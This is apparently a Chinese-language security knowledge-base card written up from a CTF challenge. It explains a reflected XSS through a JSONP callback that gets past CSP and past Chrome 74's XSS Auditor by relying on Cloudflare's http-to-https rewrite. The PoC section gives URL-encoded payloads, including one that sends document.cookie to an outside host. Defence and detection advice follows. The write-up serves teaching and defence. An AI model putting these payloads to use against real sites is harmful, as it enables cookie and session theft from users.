---
id: web-generic-xss-chrome-xss-auditor-cdn-http-https-upgrade-mismatch
title: Chrome XSS Auditor 绕过：反射 XSS 中 script src 故意写 http:// 经 Cloudflare CDN 自动升级为 https:// 并补引号，URL 与响应失配放行
type: scenario
domain: web
path: web/generic/xss
technique: xss-auditor-cdn-http-https-upgrade-mismatch-bypass
tags:
- xss
- filter-bypass
- chrome
- xss-auditor
- cloudflare
- cdn
- reflection
- legacy-browser
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1318
  verified_at: '2026-12-16T13:30:47+08:00'
  notes: 已对照原文与图 04/05 核对：report.php?callback= 无过滤反射 XSS、Content-Type text/html、CSP default-src 'self'、payload 的 script src 写 http:// 经 Cloudflare CDN 自动升级为 https 并给 src 补双引号（view-source 截图确认）、与 URL 文本失配绕过 Chrome 74 XSS Auditor、callback=location.href='http://xss.f1sh.site/?'+document.cookie 带出 cookie 得 flag，均与原文一致。dedup likely_duplicate 0.9412 为既有卡 web-generic-xss-chrome-xss-auditor-reflection-mismatch-bypass（服务端输出字符替换/实体编码造成失配），本卡是服务端无变换、由 CDN 自动 HTTPS 升级加引号造成失配，机制/触发/PoC 不同，worker --force append_scenario 理由成立，并列保留；dup-scan 无涉及 pair。无 sources 字段、domain=web 与 path 首段一致、无比赛名。原文无组件版本，已 --clear。未验证点：未复测 Chrome 74 与 CDN 重写行为。
url: /docs/web/generic/xss/web-generic-xss-chrome-xss-auditor-cdn-http-https-upgrade-mismatch/
draft: false
kb_aliases:
- XSS Auditor 绕过 Cloudflare
- http 自动升级 https 绕 Auditor
- CDN 重写响应绕 XSS 过滤器
- XSS Auditor bypass cdn
- 协议升级失配绕过
- Chrome XSS Auditor chrome74
---

## 一句话结论

同源 `report.php?callback=` 把 callback 原样拼进响应且 `Content-Type: text/html`，无任何过滤，可用 `<script src=https://同源/report.php?callback=alert(1);console.log></script>` 绕过 CSP 形成反射 XSS；但后端不做字符变换，Chrome 74 的 XSS Auditor 会因响应与请求 URL 完全一致而拦截。绕过：把 payload 中的脚本地址故意写成 `http://`（明文），经过 Cloudflare CDN 时被自动改写为 `https://` 且给 `src` 补上了双引号——响应成了 `<script src="https://...">`，与 URL 中的 `http://...无引号` 不一致，Auditor 的反射比对失配而放行；最终 callback 用 `location.href='http://xss/?'+document.cookie` 把 bot 域 cookie 带出。

## 原理

- **反射点**：`report.php` 是上一题（rblog）的 report 域后续题；页面 JS 里可见 `/report.php`。测试 `report.php?callback=test` 返回 `test(...)` 形式的 JSONP；往 callback 塞 `%3Cscript%3E` 直接被原样输出，无任何过滤，且响应 `Content-Type: text/html; charset=UTF-8` → 可反射执行 HTML/JS。
- **CSP 下仍需同源脚本**：页面 CSP `default-src 'self'`（内联被禁）→ 用 `<script src=https://report-rblog.../report.php?callback=alert(1);console.log></script>`，让同源(子域) report.php 的 callback 回显充当外链 JS，即 Bypass CSP 的反射 XSS。
- **XSS Auditor 的拦截模型**：Chrome（约 4~78，本题 bot 为 Chrome 74）在渲染前把响应 HTML 中解析出的危险 token 与请求 URL 原文比对；若响应中的脚本片段能在 URL 里找到同样的文本，就判定为反射型 XSS 并拒绝执行。本题后端不对任何字符做变换 → 响应中的 payload 与 URL 里的完全一致 → 被拦。
- **Cloudflare CDN 的隐式改写（关键）**：题目使用 Cloudflare；当请求 URL/响应中脚本 `src` 的协议写成 `http://` 时，Cloudflare 的 Automatic HTTPS Rewrites 一类的功能会把响应里的 `http://` 升级成 `https://`，并且浏览器/响应呈现为给 `src` 加了双引号（截图中响应为 `<script src="https://report-rblog.../report.php?callback=alert(1);console.log"></script>`）。URL 里是 `src=http://...`（无引号），响应里是 `src="https://..."` → 文本不一致 → Auditor 比对失配 → 放行。
- **结果**：改为带外 callback 后（`location.href='http://xss.f1sh.site/?'+document.cookie`），bot 访问 payload URL 时执行 JS 把 report 子域下 cookie（含 flag）带到攻击者服务器。该机制并非题目后端手动处理，而是 CDN 的自动升级，属于「基础设施层响应改写」造成的 Auditor 失配。
- **与另一失配锚点对比**：rblog 一题是利用后端 JSON 化把中文句号 `。` 转成 `\u3002` 制造失配；本题后端没有任何变换，靠 CDN 的协议升级/补引号制造失配。共同点都是「响应与 URL 文本不一致 = XSS Auditor 失效」。

## 触发条件

- 存在反射型 XSS（callback/path 回显进 `text/html` 响应且可执行）；
- 目标浏览器为开启 XSS Auditor 的旧 Chrome（约 Chrome 4~78；本题 Chrome 74）；Firefox 无此机制。
- 后端不做（或没有足以阻止执行的）字符变换，否则 Auditor 直接被绕/被拦。
- 响应链路前面有会自动改写内容的中间件/CDN：自动 HTTPS 升级（Cloudflare Automatic HTTPS Rewrites）、补引号/规范化标签属性、注入注释、压缩重写……本例是 Cloudflare 把 `http://` → `https://` 并补 `"`。
- 反射内容里可以主动写 `http://`（非 https）且改写后的 HTTPS 版本仍指向可提供了 JS 的回显端点（同源 JSONP/callback）。

## 利用步骤

1. 在 report 子域找到 `report.php`，测 `?callback=test` 返回 `test(...)` JSONP；`?callback=%3Cscript%3E` 原样输出且 Content-Type text/html → 反射 XSS。
2. 看 CSP（`default-src 'self'`）→ 用同源 `<script src=同源回显端点?callback=JS></script>` 形式（即 report.php 自引用）绕 CSP。
3. 直接 payload 会被 Chrome 74 XSS Auditor 拦（响应与 URL 一致）。
4. Fuzz 发现把 `src` 的协议写成 `http://`（不是 https）即可绕过：看 `view-source:` 响应是 `<script src="https://report-rblog.../report.php?callback=alert(1);console.log"></script>`（CDN 把 http 升级成 https 并补引号），与 URL 中写 `http://` 的 payload 文本不一致。
5. 把 callback 换成带外：`callback=location.href='http://xss.f1sh.site/?'+document.cookie;console.log`，把 payload 做 URL 编码后提交给 bot。
6. bot 用 Chrome 74 打开 → Auditor 放行 → JS 执行 → 打回的请求 cookie 含 flag。

## PoC

```text
# 反射点 & JSONP
GET /report.php?callback=test            -> test(...)
GET /report.php?callback=%3Cscript%3E    -> <script> 原样输出（text/html）

# CSP 下用同源脚本（自引用 callback 端点）
?callback=%3Cscript%20src=https://report-rblog.../report.php?callback=alert(1);console.log%3E%3C/script%3E

# Chrome 74 XSS Auditor 会拦（响应与 URL 一致）——改成 http://
?callback=%3Cscript%20src=http://report-rblog.../report.php?callback=alert(1);console.log%3E%3C/script%3E
#  view-source 响应：<script src="https://report-rblog.../report.php?callback=alert(1);console.log"></script>
#  （Cloudflare 自动升级 http->https 且补了双引号 → 与 URL 失配 → 放行）

# 最终带外 payload（callback 内 JS，URL 编码后提交 bot）
?callback=%3Cscript%20src=http://report-rblog.../report.php?callback=location.href='http://xss.f1sh.site/?'+document.cookie;console.log%3E%3C/script%3E
```

（截图显示 Chrome 74 弹出 alert(1)，view-source 中 `src` 为 https 且带引号。）

## 变体与关联

- **同一失配原理卡**：[[web-generic-xss-chrome-xss-auditor-reflection-mismatch-bypass]]（输出端实体编码/字符替换造成的反射失配）；[[web-generic-xss-csp-self-jsonp-srcdoc-html-entity-quote-backslash-escape]]（rblog 一题：后端 JSON 转义中文句号 为 \u3002 失配 + srcdoc 实体编码 + JSONP CSP 绕过）。
- **变体**：任何在响应与 URL 之间引入差异的中间层都可替代 CDN —— 服务器端 gzip 无影响但「HTML 规范化/标签重写/属性补引号」类代理（CDN、WAF HTML 重写特性、F5/BigIP iRule、Cloudflare Rocket Loader 等）会改写响应；反之也可利用后端对 URL 的规范化（如 `%7B` 与 `{`、大小写、重复参数合并）。
- **边界**：Chrome 78 起 XSS Auditor 移除，现代浏览器无效；Cloudflare 自动 HTTPS 升级是可选功能，是否开启需实测（`view-source:` 对比响应）；payload 需要能引用被改写的 http 链接。
- **检测**：同一响应在 `view-source:` 与 URL 文本间存在协议/引号差异；CDN 响应头（cf-cache-status/server: cloudflare）可作为灰度线索。

## 检测与防御

- **防御**：从根上修反射 XSS（输出编码、CSP 收紧 + nonce/strict-dynamic）；不要依赖 XSS Auditor（已废弃）；CDN 的自动 HTTPS 升级/响应重写功能对安全不是防护（反而可能帮攻击者制造差异）；WAF/浏览器过滤器不作为安全边界。
- **检测**：URL 的 callback/path 参数含 `<script`、`http://` 内嵌链接；同源 JSONP 端点被 `<script src>` 加载；响应中出现 CDN 添加的 https/引号改写痕迹；Chrome 旧版本访问日志。
- **注意**：XSS Auditor 是驻留在旧 Chrome 的补丁式防护，从未是可靠安全机制。
